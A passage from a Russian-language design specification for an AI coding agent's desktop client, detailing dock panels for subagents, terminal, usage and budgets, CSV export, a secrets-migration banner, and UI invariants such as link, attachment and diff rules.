   Палитра не дублирует логику экранов: пункт «Go to» вызывает тот же переход `NavigationCubit`,
   что и сайдбар.
5. **Диалоги не накладываются.** Одновременно открыт не больше одного модального окна. Второй
   вопрос агента (T-22) или запрос разрешения ждут в ленте строкой «Question pending» или
   карточкой одобрения; модальное окно поверх модального не открывается.
6. **Панели инструментов вместо инспектора.** Бывшие вкладки инспектора — Plan (R-19), Timeline
   (A14), Usage (D-09), Agents (A15), Branches (A10) — стали панелями дока наравне с Files, Diff,
   Terminal и Protocol. Панель без данных не предлагается: Timeline — без соответствующего
   расширения агента, Agents — пока у сессии в фокусе нет вызова `agent` с
   `_meta.codelab.subagent` (A15, «Панель Agents v1»), Usage — пока агент сессии в фокусе не
   объявил ни `usage`, ни `usageLedger` (A17), Branches — без `sessionTree`.
6a. **Split view (29).** В центре одна или две панели сессии; третья сессия, открытая сбоку,
   заменяет ту, что не в фокусе. Фокус — по клику в панель; к сессии в фокусе привязаны панели
   инструментов и сочетания композера. Закрытие панели сессии не закрывает сессию, она остаётся в
   сайдбаре.
6b. **Ширина окна.** Док справа колонкой — при окне ≥ 1280 px, уже — выдвижная панель поверх
   ленты. Split view — при ширине центральной области не меньше 2 × 560 px; иначе «Open to the
   side» открывает сессию вместо текущей. Лента не уже 560 px.
7. **Узкий макет (D-21).** Граф тот же; сайдбар (`minimal`) и док становятся выдвижными
   панелями, лента и композер занимают всю ширину, split view недоступен.
8. **Ключи тестов:** `nav-<destination>`, `palette-item-<id>`, `tool-pane-<pane>`,
   `tool-toggle-<pane>`, `session-pane-<sessionId>`, `sidebar-project-<project>`,
   `settings-nav-<page>`.

**A14. Хронология хода (после MVP, D-22, Could).** Панель дока «Timeline» показывает шаги
цикла последнего или выбранного хода. Границы шагов и usage шага приходят в
`_meta.codelab.*` по OpenSpec change вместе с расширением usage (`add-usage-extension`, L-11);
форма полей задаётся этим change, не здесь.

1. Строка шага: номер, модель, токены входа и выхода, время, заполненность контекста после шага,
   число вызовов инструментов; сжатие (K-01, K-02) — отдельная строка между шагами.
2. Раскрытие шага показывает его вызовы (`AcpToolRowData`, §12.1.6); клик по вызову прокручивает
   ленту к строке вызова и кратковременно подсвечивает её.
3. Без расширения вкладка скрыта (A13, шаг 6): границы шагов из одного `tool_call` не
   восстанавливаются, и app их не угадывает.
4. Данные строит kit (`TurnTimelineView`, вводится тем же change); app только рисует.

**A14a. Субагенты и список задач в ленте (C-06, C-20; change `add-subagents-and-tasks`, D24, D25,
D27; артборд 30 холста «CodeLab Desktop — Feature UI/UX», утверждён; отклонённый вариант — 30a).** Компактный
вид, ориентир — Claude Code; протокол и ядро для него не меняются, всё — проекция kit:

1. **Операции со списком задач** (`task_*`) — тихие строки без рамки и тега: иконка списка и
   «Tasks #1–#4 added to the plan», «Task #2 done»; подряд идущие сливаются. Kit узнаёт их только
   по ключу `plan._meta.codelab.taskChange.toolCallId` успешного вызова (D35 change
   `add-subagents-and-tasks`), без сравнения планов и порядка кадров. Ошибка операции —
   обычная строка вызова с причиной. Операции потомков — такие же тихие строки во вложенном списке
   строки `agent`; сливаются только с соседями того же родителя (D48 п. 3 change).
2. **Завершённый `agent`** свёрнут в одну строку: глиф статуса, `Subagent <type>: <description>`,
   справа «4 tool calls · 18.2k · 48s» (итог `_meta.codelab.subagent.summary`), шеврон. Тег «Done»
   и `#id` пункта в свёрнутом виде не показываются; «Failed» и «Cancelled» остаются. Раскрытие —
   дерево шагов (этап 2) и отчёт.
3. **Работающий `agent`** свёрнут: справа «N tool calls», под строкой хвост — три последних вызова
   потомков и «+N more tool calls»; токенов у работающего нет — только в итоге завершённого (Q15);
   строка прогресса — только без вызовов потомков.
4. **Вопрос потомка** — блок под строкой `agent` корневого уровня с путём «review › explore wants
   to run», заголовком вызова (команда или инструмент и путь — `Write .codelab/config.yaml`, без
   раскрытия `{}`), тегом риска тем же видом, что у корня, и обычной панелью решения; отдельной
   пометки критичности в app пока нет ни у корня, ни у потомка (follow-up F.2 change); деревья предков не раскрываются, заголовок задачи спрашивающего — в подсказке.
   В дереве вызов виден на своём месте (change `add-subagents-and-tasks`, D44 п. 4).
5. **Сводка плана над композером** скрыта, пока открыта панель Plan.

**A15. Доска субагентов и фоновых задач (после MVP, D-25, Could; agent-core-architecture
§17.3.7, §17.9.11).** В 1.0 из неё входит только панель Agents v1 (ниже); пункты 1–6 — доска этапов
3–6 (§17.3.1), которая встаёт в ту же панель.

**Панель Agents v1 (1.0; решение пользователя 2026-11-12, Q13; design.md change
`add-subagents-and-tasks`, D33; артборд 16).** Проекция kit над данными, которые уже приходят по
этапам 1 и 2; протокол, ядро и CLI для неё не меняются.

1. **Источник** — `SessionView.subagents`: по строке на каждый вызов `agent` сессии с
   `_meta.codelab.subagent` (D28), включая вызовы потомков из дерева `parentToolCallId` (D21) и
   реплей `session/load`. Kit не разбирает `title`, строку прогресса и отчёт; список — функция
   транскрипта, поэтому реплей и дубли кадров строк не удваивают, а поздний кадр не возвращает
   завершённого субагента в `running`.
2. **Строка:** тип, заголовок (`rawInput.description`), состояние `running`, `waiting for approval`,
   `done`, `failed` или `cancelled`, время (у работающего — от первого кадра по часам клиента, у
   завершённого — из итога D24), вызовы и токены (из итога; у работающего — только число вызовов
   поддерева), последнее действие (`title` последнего вызова поддерева; у `failed` — `failure`),
   отступ по глубине, метки `#N` пунктов списка с этим владельцем.
3. **Одобрение.** Строка спрашивающего потомка помечается «waiting for approval»; «Go to approval»
   прокручивает ленту к блоку одобрения под строкой `agent` корня (A14a, п. 4). Решение — только в
   ленте.
4. **Дерево шагов** выбранной строки — её вызовы и вызовы её потомков в компактном виде строк ленты,
   только для показа; это не транскрипт ребёнка (тексты потомков на провод не идут).
5. **«Show in transcript»** прокручивает ленту к строке `agent` корня и подсвечивает её; для строки
   глубже 1 раскрывает путь до вложенной строки `agent`.
6. **Доступность:** панель есть, пока у сессии в фокусе есть хотя бы одна строка списка; у
   стороннего агента без `_meta.codelab.subagent` её нет. Объявление в `initialize` условием не
   служит.
7. **Нет в v1:** `queued` и `waiting` (неотличимы без снимка), шаги, токены работающего,
   стоимость, признак «нет вывода N с» (данные этапа 2 не отличают паузу в вызовах от работы модели
   потомка), «Stop», «Open transcript», «Message», «Background jobs», A2A-типы, чип статус-бара и счётчик на переключателе Agents
   (решение пользователя 2026-11-12, Q14), вид CLI `tasks`. Что добавят этапы: 3 — фоновые субагенты вне хода; 5 — снимок
   `_codelab/subagents/update` как источник строк при `subagentBoard` (состояния, шаги, токены,
   стоимость), «Stop» и «Open transcript», чип статус-бара и счётчик на переключателе, вид CLI `tasks`; 4 — номер запуска и продолжение
   (C-17); 6 — раздел «Background jobs»; E-22 — строки `a2a:<имя>`.

**Доска (этапы 3–6).** App объявляет `clientCapabilities._meta.codelab.subagentBoard: {"version": 1}` и
`jobBoard: {"version": 1}`. Доска есть, только если агент объявил ту же capability; иначе дети и задачи
видны только как строки `tool_call` ленты и как ответ команды агента `/tasks` из палитры.

1. **Субагенты.** Строка — снимок `_codelab/subagents/update`: `type` (A2A — тип
   `a2a:<name>`, E-22), `description`, `state`, время по `startedAt`/`endedAt`, `steps`,
   `toolCalls`, `tokens`, `cost`, `lastActivity`, номер запуска `run` (C-17); фоновые дети
   (`background: true`) остаются на доске вне хода.
2. **Действия ребёнка.** «Open transcript» — `_codelab/subagents/history`; реплей рисуется в
   отдельной панели `CodeLabTranscriptPanel` только для чтения и в ленту сессии не попадает. «Stop» —
   `_codelab/subagents/cancel`. Отправить сообщение ребёнку (C-17, D-25) в §17.3.7 метода нет:
   кнопка «Message» появляется только после OpenSpec change, который его вводит.
3. **Фоновые задачи (T-10).** Строка — снимок `_codelab/jobs/update`: `command`, `state`,
   `exitCode`, время; хвост вывода — `_codelab/jobs/output` с `tail`; «Kill» —
   `_codelab/jobs/kill`.
4. **Запрос разрешения ребёнка** приходит обычным `session/request_permission` родителя с
   префиксом в `title` и рисуется блоком одобрения под строкой `agent` корневого уровня (A14a, п. 4; §17.3.7). Строка ребёнка на доске
   получает пометку «waiting for approval» и действие «Go to approval», как в панели v1 (п. 3 выше).
5. Статус-бар показывает чип «N running» при работающих детях или задачах; клик открывает
   панель Agents.
6. CLI (U-21): те же данные kit рисует полноэкранный вид `tasks`, который открывается только
   командой `/tasks` (Ctrl+T в TUI прячет и показывает список задач, §12.2; design.md change
   `add-subagents-and-tasks`, D26); без capability — только текст `/tasks`.

**A16. Панель терминала пользователя (1.0 с ограничениями, D-28; OpenSpec change `add-integrated-terminal`).**
Входит в 1.0 с ограничениями — итерации 1–2 change; доработка (Q24, итерация 3: Ctrl+`, палитра, приёмочный тест) — после 1.0, change `add-terminal-keys-and-isolate` (решение пользователя 2026-11-12, вариант 2; обработчик выхода из app перенесён в 1.0 тем же днём, пересмотр варианта 2; design.md change, D14, «Известные ограничения терминала в 1.0»).
Поведение задаёт change: требования — `specs/integrated-terminal/spec.md`, решения и риски —
[`design.md`](../../../../openspec/changes/archive/2026-11-22-add-integrated-terminal/design.md) (решения пользователя 2026-11-11). Здесь — только место панели в рабочем
месте и связь с остальными экранами.

1. **Место.** Панель Terminal — одна из панелей дока инструментов справа (A13, шаг 0), вкладка
   дока наравне с Plan и Protocol. Внутри — свои вкладки shell, «+», закрытие вкладки; предела
   числа вкладок нет. Ширина — общая ширина дока. Отдельной нижней строки и переключателя
   положения нет. «Maximize» на всю центральную область и разбиение дока по вертикали в change
   не входят (Q10): разбиение — общее для всех панелей, отдельный change.
2. **Вход.** Переключатель Terminal в шапке, Ctrl+` на всех платформах (решение Q5; сочетание
   сопоставляется по физической клавише `` ` ``, поэтому работает и на русской раскладке, где
   эта клавиша даёт `]`) и команда `/terminal` палитры (A13). Ctrl+` вне
   терминала открывает панель и фокусирует вкладку; из терминала — возвращает фокус композеру,
   панель остаётся открытой. Это уточняет общее правило A13, шаг 3 («повторное сочетание
   закрывает панель»): Terminal закрывают переключатель или крестик вкладки дока. Ctrl+Shift+` —
   новая вкладка. Фокус в терминале отдаёт shell остальные клавиши, в том числе Esc и
   Ctrl-сочетания рабочего места. Вкладки терминала принадлежат **сессии** (решение Q4,
   пересмотрено 2026-11-11, как в Claude Code desktop): при выборе другой сессии панель показывает
   её вкладки, процессы прежней продолжают работать. Вкладки живут до закрытия пользователем или
   выхода из app — смена проекта, другой агент и потеря соединения их не закрывают (Q18). Без
   активной сессии панель показывает подсказку «Open a session to use the terminal» и shell не
   запускает (Q17).
3. **Рабочая папка.** Вкладка стартует в `cwd` своей сессии на момент создания (Q19); `cd` внутри
   её не меняет (односторонняя связь, требование change). Shell —
   `$SHELL -l` с окружением app (Q9).
4. **Граница с агентом.** Команды выполняются от имени пользователя вне одобрений агента
   (§10 AGENTS.md охраняет действия агента). Вывод не проходит редакцию секретов; при первом
   открытии панели за запуск app — предупреждение об обоих фактах, закрывается крестиком (Q7). Агент вывода не получает: передача
   вывода в промпт — будущее расширение (Non-goals change), не часть D-28.
5. **Терминалы агента** (`terminal/*`, клиентская сторона ACP) в эту панель не попадают: они
   остаются строками инструмента в ленте (A1, §12.1.6).
6. **Где нет панели.** Мобильные и web (§12.8, профиль без процессов) и платформа, где PTY
   недоступен: тогда нет ни переключателя, ни `/terminal`, Ctrl+` ничего не делает. Сессия
   WebSocket-агента на другом хосте панели не мешает: вкладки привязаны к локальной папке
   проекта, а не к `cwd` сессии.
7. **Ключи тестов:** `tool-pane-terminal`, `tool-toggle-terminal`, `terminal-tab-<id>`,
   `terminal-tab-close-<id>`, `terminal-new-tab`, `terminal-disclosure`, `palette-item-terminal`.

**A17. Панель Usage (D-09, C-13; OpenSpec change `add-desktop-usage-pane`, решения пользователя
2026-11-17, Q1–Q10 — все (а); поправки change `fix-usage-pane-live-cards`, решения пользователя
2026-11-18, Q1–Q6 — все по рекомендации).** Вкладка дока `ToolPane.usage` показывает расход сессии в фокусе
(экран 17, артборд «17 Usage pane»; блок «Session deadline» — change `add-session-deadline`).

1. **Слои.** Как у Agents (A15), а не как у Files: своего порта данных нет, всё — из `SessionView`.
   `codelab_ui` — организм `CodeLabUsagePane` без логики. `apps/codelab_desktop/lib/features/usage/`:
   `application/` (без Flutter и `dart:io`, правило сторожа) — `UsagePaneData`, маппер
   `usagePaneDataOf`, подписи шагов, правило обновления журнала, сборка CSV; `presentation/` —
   слот дока `WorkbenchUsagePane` (сигнал «панель показана», тик таймера бюджета). Данные панели
   собирает `ActiveSessionCubit` в той же подписке на `SessionHandle.view`, что и строку статуса
   (A7); второй подписки нет. Ревизии `SessionView` приходят на каждый фрагмент ответа, поэтому
   данные панели кэшируются: `usagePaneDataOf` пересчитывается только при смене сессии, `cwd`,
   identity `usage` и `usageLedger` или ревизии транскрипта (её признак — identity всех `ToolCallItem` ленты;
   индекс вызовов для подписей шагов строится один раз на ревизию, D4); для блока «Turn budget» ключ кэша расширяется статусом сессии и списком ожиданий одобрений корня хода (`SessionView.approvalWaits`, сравнение по значению; заголовок, Time и тик, п. 6; D5 change `fix-usage-pane-live-cards`). Сохранение CSV — порт
   `UsageCsvSaver` в `lib/core/platform/` (`file_selector` и `dart:io`).
2. **Доступность** (`usageAvailable`, Q7). `usageLedger` не `unavailable` — полная панель; есть
   только `usage` (`awaiting` или `reported`) — карточки из `usage.session`, заметка `This agent
   does not provide usage history.`, без таблиц, CSV и «Rebuild»; нет ни того, ни другого — панели
   нет (переключателя, вкладки и пункта палитры), раскладка не меняется. Пункт палитры — `Usage`,
   команда `/usage-pane`: имя `/usage` остаётся у команды агента.
3. **Состав** (Q3, Q8, Q9). Шапка `This session`, «Rebuild from log»
   (`refreshUsageLedger(rebuild: true)` без подтверждения), «Export CSV», строка состояния журнала
   (`Ledger: up to date · N records`, `rebuilt from journal (<reason>) · N records`, `in memory`,
   `not saved`). Пересборка с причиной `stale` или `missing` — штатное обновление ленивого кэша
   `usage.json` после хода или у новой сессии — показывается как `Ledger: up to date · N records`,
   причина — в подсказке строки `refreshed from the session journal (<reason>)`; `invalid`,
   `explicit` и незнакомая причина — `rebuilt from journal (<reason>)` (D7, Q5 (а) change
   `fix-usage-pane-live-cards`; причины на проводе и текст `/usage` не меняются).

   Карточки строятся целиком из одного агрегата (D1, Q1 (в) change `fix-usage-pane-live-cards`):
   из `total` журнала, если журнал для показа есть и `ledger.seq ≥ usage.lastSeq`; иначе из
   `usage.session` (как строка статуса A7); без живых снимков — из журнала. Так во время хода и
   пока журнал после хода `loading` или `failed` с отставшим журналом, карточки идут за снимками, а
   после ответа журнала совпадают с таблицами и CSV. Журнал и снимки в одной карточке не
   смешиваются; таблицы и CSV — только из журнала.
   * Input — `input + cacheRead + cacheWrite`, как A7; вторая строка `cache read N · write N`;
   * Output — `output`, вторая строка `reasoning N`;
   * Cost — «~», `—` и `price unknown`, тексты причин A7; у агрегата без шагов, без `cost`, с нулевыми
     токенами (и `reasoning`) и без причин неполноты — `—` и `no usage yet` (у пустой сессии агент не шлёт ни
     `cost`, ни `currency`, поэтому `$0.00` не показывается; D8, Q6 (а));
   * Turns · steps — `<ходы> · <шаги>` и `avg N.N steps per turn` в целых; ходы — `turnCount`
     журнала или `usage.session.turns` (§12.1.5, п. 3); без числа ходов — только шаги. Число ходов
     снимков может быть больше журнального (ход от уведомления субагента журнал сливает с
     предыдущим, R2 change `add-usage-ledger`), поэтому во время хода карточка иногда показывает
     на ход больше, чем строк в `Per turn` (R1 change `fix-usage-pane-live-cards`).

   Карточка с неполной суммой (значение с «~») рисуется тоном `warning`. Решение принимает
   application (`UsagePaneCard.approximate`, правила те же, что у «~»), виджет берёт тон из данных.
   Карточка со значением `—` тона не получает.
   
   «Turn budget» — п. 6. «Per turn» — ходы от нового к старому, `N · “<title>”`, пометка
   `running`, раскрытие до шагов `step <index + 1> · <подпись>` (модель — в подсказке), строка
   `subagents · N runs` — в раскрытом ходе после его шагов. «Per model» — модели журнала (`<provider> / <id>`) и строки `Subagents` и
   `Summaries`. Строка без usage — `—` во всех столбцах, без цены — `—` в Cost; нулей вместо
   неизвестного нет (DSK-11). Числа — функции kit `usage_format.dart`. Ширина столбцов Input, Output,
   Cost — по самому широкому значению таблицы, общая для шапки и всех строк: значение не обрезается
   (фиксированные 64 px резали `$0.00058` до `$0.0005` — ручная проверка 4.1, design.md change, D16).
   Отступления от артборда:
   нет пометки `fallback` (её нет в журнале), есть строки `Subagents` и `Summaries` и строка
   состояния журнала.
4. **Обновление журнала** (Q4). `refreshUsageLedger(id)` без `rebuild` уходит, когда панель
   показана (вкладка активна, док виден), сессия не `running` и не `cancelling`, журнал `idle` или
   `loaded` с `seq < usage.lastSeq`, и автоматический запрос ещё не уходил для этого
   `usage.lastSeq` **или** журнал вернулся в `idle` из другого состояния. Возврат в `idle` — сброс
   kit при переподключении или загрузке; `lastSeq` при этом может не измениться, и без нового
   запроса панель ждала бы следующего хода. Поэтому возврат в `idle` даёт ровно один новый
   автозапрос при том же `lastSeq`. Учёт ведётся по сессии в фокусе, смена сессии его сбрасывает.
   Поводы получаются сами: показ, конец хода, фоновое сжатие, загрузка, переподключение, смена
   фокуса. `failed` сам не повторяется — только «Retry» и «Rebuild». Опроса нет.
5. **Подпись шага** (Q6) — по транскрипту клиента: первый `toolCallId` шага среди вызовов
   корневого уровня — метка и деталь `ToolRowFormatter` (`Read lib/acp_transcript_panel.dart`),
   остальные вызовы — ` +N`; без вызовов — `reply`; вызов не найден — `N tool calls`.
6. **Бюджет хода** (C-13, Q5). Источник — `usage.budget` (§12.1.5, п. 3b), поле `budget` снимков
   `step` и `turn`: агент шлёт его только при заданных `max_tokens`, `max_cost` или
   `max_duration`. Блок стоит между карточками и `Per turn` и не зависит от журнала: он есть и у
   агента без журнала (п. 2). Заголовок `This turn` во время хода (`running`, `cancelling`) при неитоговом
   бюджете, иначе `Last turn`: от начала нового хода до его первого снимка `step` — `Last turn` прошлого
   хода без тика (`ended`, решение пользователя Q11 (а)). Строки Steps, Tokens,
   Cost, Time — только присутствующие в `budget`, с полосой и подписью `<израсходовано> / <лимит>`:
   `3 / 50`, `92.0k / 200.0k` (`formatUsageTokens`), `$0.41 / $0.50` (`formatUsageMoney`),
   `3:00 / 10:00` (`m:ss`, от часа `h:mm:ss`, формат — маппер desktop). Тон в целых без переполнения: `warning` при
   `used ≥ ⌈4·limit/5⌉` (`limit − limit ~/ 5`), `danger` при `used ≥ limit`; больше 100 % — в подписи как есть, полоса не
   длиннее 100 %, лимит 0 — полоса полная, `danger`. Без израсходованной стоимости — `— / $0.50`,
   `not checked: price unknown`, без тона; подсказка Tokens — `input + output, including subagents`;
   под блоком — `When a limit is hit, the turn stops at the next step boundary.` Бюджет «живой»,
   пока сессия `running` или `cancelling` и бюджет не итоговый. У живого бюджета Time —
   `usedMs + max(0, (now − receivedAt) − W)`, где `W` — длительность объединения интервалов
   ожидания одобрений корня текущего хода (`SessionView.approvalWaits`, §12.1.5, п. 3c), обрезанных
   отрезком `(receivedAt, now]`; ожидающее одобрение — интервал до `now` (D4, Q2 (б) change
   `fix-usage-pane-live-cards`). Поэтому Time не откатывается при запросе одобрения, стоит, пока оно
   ждёт, и не прыгает вперёд после ответа; два одновременных одобрения вычитаются один раз, как в
   цикле (§5.2 `05-agent-loop.md`). Одобрение субагента Time корня не останавливает: цикл корня это
   время считает (Q4 (а)). Во время `cancelling` Time идёт до итогового снимка `turn`: цикл считает
   время до `TurnEnded`. Отрицательная разность — ноль, сложение насыщающее до 2⁶³ − 1; у
   неживого бюджета — `usedMs` снимка. Тик — `Timer.periodic` раз в секунду в
   `WorkbenchUsagePane`, как у Agents (A15): идёт, пока панель смонтирована, бюджет живой, нет
   ожидающего одобрения корня и есть `duration`; признак тика даёт application, часы виджета
   (`clock`) внедряют тесты. Без `budget` блока нет.
7. **CSV** (Q2). RFC 4180, разделитель `,`, CRLF, UTF-8 без BOM. Столбцы
   `kind,turn,step,title,model,input,output,cache_read,cache_write,reasoning,cost,currency,partial`.
   Строки хронологически: `turn`, его `step` и `subagents`, затем `model`, группы сессии
   `subagents` и `summaries`, последней — `total`. Токены целыми, деньги — `formatUsageMoneyExact`
   kit, неизвестное — пустая ячейка, причины через `;`. У «немой» строки (без usage: счётчики
   нулевые и `noUsage`) пусты все числовые ячейки, включая `cost` и `currency`. Текст, начинающийся
   с `=`, `+`, `-`, `@`, TAB или CR, получает префикс `'`. Порт сохранения не бросает, а возвращает
   исход `saved`, `cancelled` или `failed`; при `failed` — класс ошибки, без текста и пути. Запись
   идёт во временный файл рядом с целевым и `rename`: сбой не оставляет обрезанный CSV. Отказ в
   диалоге — без заметки; сбой записи — `Couldn't save the file.`. События `usage_pane.refresh` и
   `usage_pane.export` (`error_class` при сбое — класс исключения порта) — без пути, подписей,
   токенов и денег. Экспорт без журнала — `cancelled` без диалога и без события.
8. **Ключи тестов:** `tool-pane-usage`, `tool-toggle-usage`, `palette-item-usage-pane`,
   `usage-rebuild`, `usage-export`, `usage-ledger-status`, `usage-card-input`, `usage-card-output`,
   `usage-card-cost`, `usage-card-turns`, `usage-budget-<limit>`, `usage-turn-<index>`,
   `usage-step-<turn>-<index>`, `usage-model-<n>`.

**A13. Секреты в файле конфига встроенного агента (задача 8.11; решения пользователя 2026-11-04
R8-3, R8-4; design.md change `add-config-literal-secrets-and-migrate`, D8).** Литеральный секрет в файле
конфига не мешает старту встроенного агента, а даёт предупреждение загрузки `config.secret.in_file`.
Мост сводит его к признаку `EmbeddedAgent.secretsInConfig`. Раньше предупреждения конфига были видны
только в окне лога.
- Резолвер `lib/app/` передаёт признак в `SecretMigrationOffer`.
- `SecretMigrationCubit` (application) ведёт автомат
  `hidden → offered → planning → planReady|planFailed → applying → applied|applyFailed`.
- Порт `SecretMigrationRunner` реализован только в `lib/app/` через `SecretMigrator` из
  `codelab_embedded/io.dart` (app уже опирается на этот барель; нового ребра графа нет): `--all` для
  папки проекта, без `--force`, с тем же `CODELAB_HOME`, `CODELAB_CONFIG` и окружением, что у
  открывателя встроенного агента. Тексты ошибок — только из типизированного отчёта или имени типа,
  никогда из `error.toString()`.
- Над транскриптом — Fluent `InfoBar` уровня `warning` (как `CodeLabConnectionBanner`) с текстом
  `Secrets are stored in the agent config file.` и кнопкой `Migrate secrets`. Закрытие крестиком
  скрывает его до следующего подключения; признак вычисляется при открытии агента и до
  переподключения не пересчитывается.
- Диалог:
  - план без значений;
  - бэкенд `env` → сообщение и `Close`;
  - конфликт имени с хранилищем → текст и `Close`;
  - находки только в `CODELAB_CONFIG` → план и `Close`;
  - иначе → `Migrate`/`Cancel`.
- После переноса — `Restart agent`: повторное подключение тем же профилем, недоступно во время хода.
- Поздние результаты отбрасываются по номеру попытки. Виджеты IO не делают.

## 12.3.4. Примеры

Ответ агента «Исправил:\n\n```dart\nfinal a = 1;\n```\nГотово.» во время стрима, сразу после
прихода «```dart\nfinal a» даёт одну строку `agent-7` (`streaming: true`): в ней абзац —
закрытый сегмент `gpt_markdown`, а код — хвост, `codeBuilder(closed: false)`, моноширинно. Когда
приходит закрывающая ограда, блок кода становится закрытым сегментом и подсвечивается синхронно
(одна строка кода). «Готово.» — новый хвост. Абзац за всё время строится один раз (DSK-3).

Правка `lib/a.dart` на 1200 строк изменений при ширине ленты 1100 px в режиме `normal`: заголовок
`lib/a.dart  +900 −300`, первые 20 строк side-by-side без подсветки (вне лимита) и кнопка
«Показать полностью». Диалог показывает все строки с прокруткой.

Агент без расширения usage: статус-бар показывает `claude-sonnet  standard  usage: —`. Агент с
расширением (`_codelab/session/usage`, change `add-usage-extension`) после хода показывает
`claude-sonnet  standard  12.3k → 1.2k  $0.042 · session $1.20  62% context`.

Пользователь перетаскивает `shot.png` (800 КиБ) и `/etc/hosts` в сессию с `cwd = ~/proj`.
Агент объявил `image: true, embeddedContext: false`. Получаются чипы `shot.png · 800 КБ ·
изображение` и `hosts · 1 КБ · ссылка · вне папки проекта`. «Отправить» открывает окно
подтверждения с путём `/etc/hosts`; после «Отправить» уходят блоки `text`, `image` и
`resource_link` для `shot.png` (§12.1.7, шаг 3) и `resource_link` для `/etc/hosts`.

## 12.3.5. Инварианты

1. **DSK-1.** Виджеты `codelab_ui` НЕ ДОЛЖНЫ импортировать `codelab_client_core`, `codelab_acp_protocol` или
   плагины платформы. Модели kit превращает в модели `codelab_ui` только `ui_mappers.dart`.
2. **DSK-2.** Построение hunks и выбор `ContentBlock` ДОЛЖНЫ выполняться в kit; десктоп НЕ ДОЛЖЕН
   вычислять diff заново. Markdown ответа агента разбирает пакет `gpt_markdown` только внутри
   `codelab_ui/lib/src/rendering/`; Cubit-ы, мапперы и прочий код app НЕ ДОЛЖНЫ разбирать
   markdown (уточнение 2026-11-11, change `add-desktop-markdown`, D1, D2).
3. **DSK-3.** Закрытый блок ответа ДОЛЖЕН строиться не больше одного раза за время стрима
   ответа. Обновление хвоста НЕ ДОЛЖНО перестраивать закрытые блоки и другие элементы ленты.
   Выполняется кешем сегментов `gpt_markdown` при теме и builder'ах, созданных один раз
   (A2, шаг 2; change `add-desktop-markdown`, D3).
4. **DSK-4.** Маппер ДОЛЖЕН переиспользовать экземпляр `AcpTranscriptRow` для неизменившегося
   элемента kit (`identical`). Работа на один chunk ДОЛЖНА быть O(размер хвоста). На 2026-11-11
   не реализовано: маппер строит строки заново, а стоимость ответа держит кеш сегментов
   `gpt_markdown` (DSK-3); change `add-desktop-markdown` DSK-4 не вводит.
5. **DSK-5.** Токенизация кода больше синхронного лимита (300 строк, 16 Ki code units или строка
   длиннее 150 code units) НЕ ДОЛЖНА выполняться в UI isolate. Код больше 5000 строк, 256 Ki code
   units или со строкой длиннее 1000 code units НЕ ДОЛЖЕН подсвечиваться inline. Фоновая
   токенизация ДОЛЖНА иметь таймаут (5 с, изолят убивается; change `add-desktop-markdown`, D4).
6. **DSK-6.** Незакрытый блок кода в хвосте ДОЛЖЕН рисоваться моноширинным текстом без
   подсветки. Подсветка запускается только для закрытого блока.
7. **DSK-7.** Ссылка ДОЛЖНА открываться только по клику пользователя и только для `http`, `https`,
   `mailto`; полный адрес ДОЛЖЕН быть виден в подсказке, ссылки с другими схемами НЕ ДОЛЖНЫ быть
   активными. Изображения из ответа НЕ ДОЛЖНЫ загружаться без явного действия пользователя и
   ДОЛЖНЫ загружаться только по `https` (уточнение 2026-11-11, решение пользователя, change
   `add-desktop-markdown`, D5, D6; VIEW-12).
8. **DSK-8.** Diff ДОЛЖЕН показываться unified при ширине строки меньше 960 px и side-by-side
   при ≥ 960 px, если пользователь не выбрал форму вручную. Diff больше 300 строк ДОЛЖЕН быть
   свёрнут inline, а полный просмотр ДОЛЖЕН быть виртуализирован.
9. **DSK-9.** Смысл строк diff НЕ ДОЛЖЕН передаваться только цветом: знаки `+`/`−` и
   семантические подписи обязательны.
10. **DSK-10.** Блок мыслей ДОЛЖЕН быть раскрыт во время стрима и свёрнут после его окончания.
    Исключения: `verbose` и ручной выбор пользователя, который побеждает и переживает уход строки
    с экрана. Мысли НЕ ДОЛЖНЫ попадать в «Копировать ответ».
11. **DSK-11.** При отсутствии данных usage, стоимости или заполнения контекста статус-бар ДОЛЖЕН
    показывать состояние «неизвестно» (скрытое поле или «—») и НЕ ДОЛЖЕН показывать нули.
    Расширение ACP для usage вводится только через OpenSpec — change `add-usage-extension`
    (`_codelab/session/usage`).
12. **DSK-12.** Вид доставки на чипе ДОЛЖЕН совпадать с тем, что уйдёт в `session/prompt`:
    оба вычисляет `PromptContentBuilder.build` kit по актуальным `promptCapabilities` (VIEW-13);
    app НЕ ДОЛЖЕН выбирать вид доставки сам.
13. **DSK-13.** Вложение НЕ ДОЛЖНО уходить блоком `image` или `resource` без соответствующей
    возможности агента (VIEW-7). Без возможности файл уходит `resource_link` с пометкой (после
    отказа агента — путём текстом), а изображение без файла не отправляется.
14. **DSK-14.** Лимиты вложений (`AttachmentLimits`: 10 штук, 5 МиБ на изображение, 256 КиБ на
    встраиваемый текст, 20 МиБ встраиваемого на промпт) ДОЛЖНЫ проверяться до отправки. Каждый
    отказ ДОЛЖЕН показываться с причиной.
15. **DSK-15.** Путь вложения ДОЛЖЕН нормализоваться в realpath до проверки «вне папки проекта»;
    вложение вне `cwd` НЕ ДОЛЖНО уходить без подтверждения пользователя (VIEW-8). Предупреждения
    НЕ ДОЛЖНЫ скрываться при понижении вида доставки.
16. **DSK-16.** Presentation НЕ ДОЛЖЕН читать файлы или буфер обмена сам. Чтение выполняют порты
    `core/platform`, плагин drag&drop передаёт только пути.
17. **DSK-17.** Существующее поведение НЕ ДОЛЖНО регрессировать: встроенное одобрение и
    автопрокрутка к новому ожидающему одобрению (D-01, D-02), очередь (R-18), чек-лист (R-19),
    палитра и её сочетания (R-20), вкладки со статусом (R-21), выбор проекта (R-22), инспектор и
    лог-вьюер (R-23; карточки инспектора заменены кадрами панели Protocol решением пользователя
    2026-11-22, change `redesign-protocol-pane`, D9). Все существующие интеграционные тесты app проходят без правок сценариев;
    меняются только ожидания `permission_flow_test.dart` о виде diff в карточке одобрения
    (`AcpDiffView` в режиме `preview` вместо текстового `diffSummary`, A5, шаг 6).
18. **DSK-18.** Новые сочетания клавиш НЕ ДОЛЖНЫ переназначать существующие (Cmd/Ctrl+K, Esc,
    Cmd/Ctrl+Enter — отправка, ⌘Y / ⌥⌘Y / ⌥⌘Z / ⌥⇧⌘Z и Alt+Shift+Y / Q / X / W — ответ на одобрение,
    Alt+←/→, Alt+↑/↓). Alt+←/→, зарезервированные за навигацией инспектора (change
    `add-app-keyboard-page`, D3), привязаны к ней: в панели Protocol они выбирают предыдущий и
    следующий кадр вида Frames, а Alt+↑/↓ — предыдущую и следующую запись вида Log. Обе пары
    действуют, только пока фокус в панели и не в текстовом поле: в поле поиска Alt+←/→ на macOS
    двигают курсор по словам, и это не перехватывается (change
